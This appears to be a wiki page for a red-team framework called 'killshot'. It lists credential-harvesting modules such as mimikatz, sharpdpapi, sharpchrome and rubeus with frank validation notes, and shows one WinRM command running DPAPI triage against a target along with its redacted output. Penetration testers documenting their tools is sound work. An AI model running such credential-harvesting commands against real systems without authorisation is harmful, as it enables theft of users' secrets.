# Credential and Identity Tools

These modules require explicit sensitive confirmation where configured. Their presence in the catalog does not mean every credential path is live-validated on every OS.

| Module | Function | Honest status |
|---|---|---|
| `mimikatz` | SAM/LSA/Kerberos workflows with a module result log | Built; LSASS PPL blocked the historic `sekurlsa` path |
| `sharpdpapi` | DPAPI triage | Live-validated: found a DPAPI blob and master-key GUID; decryption was not claimed |
| `sharpchrome` | Chrome credential database handling | Executed; no Chrome login database existed on the test VM |
| `lazagne` | Multi-application credential discovery | Built; dependency/runtime-specific |
| `runascs` | Execute under supplied credentials | Built; the historic wrong-credential result is not a success |
| `rubeus` | Kerberos ticket operations | Executed on a standalone host; domain operations require AD |

**Command**

```bash
killshot winrm TARGET -u USER -p '[REDACTED]' -M sharpdpapi execute --confirm-sensitive sharpdpapi
```

**Observed result**

```text
[*] Triaging Credentials for ALL users
CredFile: [REDACTED_ID]
guidMasterKey: {[REDACTED_GUID]}
[X] MasterKey GUID not in cache
```

A discovered encrypted blob is not a decrypted credential. The wiki preserves that distinction.
